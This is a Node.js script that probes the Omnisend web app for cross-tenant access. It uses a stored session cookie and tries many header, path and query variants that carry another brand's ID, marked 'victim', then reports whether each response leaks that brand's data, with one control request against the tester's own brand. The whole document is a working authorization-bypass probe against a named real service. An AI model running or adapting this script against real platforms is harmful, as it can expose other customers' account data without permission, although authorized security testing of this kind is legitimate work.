const fs = require('fs');

const V = { brandId: '6b357f7fe0e24c98ccb52033', accountId: '6b357f7ff5c95a3d04b78c59' };
const A_ID = '6b357f081eae7ac7181e8018';
const COOKIE = fs.readFileSync('cookie1.txt', 'utf8');

const call = async (path, headers = {}) => {
  const r = await fetch('https://app.omnisend.com' + path, {
    headers: { cookie: COOKIE, accept: 'application/json', ...headers },
  });
  const t = (await r.text()).replace(/\s+/g, ' ');
  // did the response describe the victim brand instead of ours?
  const victim = t.includes(V.brandId);
  return { s: r.status, victim, t: t.slice(0, 150) };
};

const run = async (label, path, headers) => {
  const r = await call(path, headers);
  console.log(`${r.s} ${r.victim ? 'VICTIM ' : 'own    '} ${label}`);
};

(async () => {
  const hdrs = [
    ['header brandId', { brandId: V.brandId }],
    ['header brand-id', { 'brand-id': V.brandId }],
    ['header X-Brand-Id', { 'x-brand-id': V.brandId }],
    ['header X-BrandID', { 'x-brandid': V.brandId }],
    ['header Brand-Id', { 'brand-id': V.brandId }],
  ];
  for (const [l, h] of hdrs) await run(l, '/REST/brands/v1/brand', h);

  const paths = [
    ['path /brand/{id}', `/REST/brands/v1/brand/${V.brandId}`],
    ['path /brands/{id}', `/REST/brands/v1/brands/${V.brandId}`],
    ['query brandID', `/REST/brands/v1/brand?brandID=${V.brandId}`],
    ['query brand', `/REST/brands/v1/brand?brand=${V.brandId}`],
    ['query id', `/REST/brands/v1/brand?id=${V.brandId}`],
    ['query brandId+header', `/REST/brands/v1/brand?brandId=${V.brandId}`, { 'x-brand-id': V.brandId }],
  ];
  for (const [l, p, h] of paths) await run(l, p, h || {});

  // does the session endpoint itself honour a brand hint?
  await run('sessions/current ?brandId', `/REST/auth/v1/sessions/current?brandId=${V.brandId}`);
  await run('sessions/current x-brand-id', '/REST/auth/v1/sessions/current', { 'x-brand-id': V.brandId });

  // control: ours
  await run('control own', `/REST/brands/v1/brand?brandId=${A_ID}`);
})();
